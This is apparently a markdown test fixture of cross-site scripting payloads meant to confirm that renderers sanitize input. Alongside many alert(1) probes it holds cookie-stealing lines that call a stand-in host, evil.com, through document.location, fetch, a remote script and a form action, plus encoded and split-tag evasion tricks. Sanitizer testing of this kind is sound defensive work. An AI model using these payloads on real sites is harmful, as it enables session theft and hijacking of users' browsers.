# XSS Attempt Fixtures

These inputs must be sanitized by all rendering platforms. None of the scripts or event handlers below should execute.

## Script Tags

<script>alert('xss')</script>

<script>document.location='https://evil.com/?cookie='+document.cookie</script>

<script src="https://evil.com/steal.js"></script>

## Image with Event Handler

<img src=x onerror=alert(1)>

<img src="https://example.com/img.png" onload="alert('loaded')">

<img src=x onerror="fetch('https://evil.com/?c='+document.cookie)">

## Anchor with JavaScript URI

<a href="javascript:alert(1)">click me</a>

<a href="javascript:void(document.location='https://evil.com')">safe link</a>

<a href="  javascript:alert(1)">leading spaces in href</a>

<a href="JAVASCRIPT:alert(1)">uppercase javascript URI</a>

## Iframe Injection

<iframe src="https://evil.com"></iframe>

<iframe src="javascript:alert(1)"></iframe>

<iframe src="data:text/html,<script>alert(1)</script>"></iframe>

## SVG with Event Handler

<svg onload=alert(1)>

<svg><script>alert('svg-xss')</script></svg>

<svg><image href="x" onerror="alert(1)"/></svg>

## CSS-Based Attacks

<div style="background:url(javascript:alert(1))">styled div</div>

<div style="behavior:url(xss.htc)">behavior div</div>

<div style="width:expression(alert(1))">expression div</div>

## Markdown Link with JavaScript URI

[Click here](javascript:alert(document.cookie))

[Another link](javascript:void(0);alert(1))

[Data URI link](data:text/html,<script>alert(1)</script>)

## Markdown Image with Data URI

![img](data:text/html,<script>alert(1)</script>)

![img](data:image/svg+xml,<svg onload=alert(1)>)

## Details/Summary with Event Handler

<details open ontoggle=alert(1)>
<summary>Click to expand</summary>
Content here
</details>

<details open ontoggle="fetch('https://evil.com')">
<summary>Harmless looking</summary>
Malicious
</details>

## Input and Form Injection

<input type="text" onfocus="alert(1)" autofocus>

<form action="https://evil.com/steal"><input type="submit" value="Submit"></form>

<button onclick="alert(1)">Click</button>

## Encoded Attacks

<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;">HTML entity encoded</a>

<a href="&#x6A;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3A;alert(1)">Hex entity encoded</a>

## Nested and Obfuscated

<div><div><div><img src=x onerror=alert(1)></div></div></div>

<scr<script>ipt>alert(1)</scr</script>ipt>

<!--<script>alert(1)</script>-->

## Event Handlers on Various Elements

<body onload=alert(1)>

<marquee onstart=alert(1)>

<video src=x onerror=alert(1)>

<audio src=x onerror=alert(1)>

<object data="javascript:alert(1)">
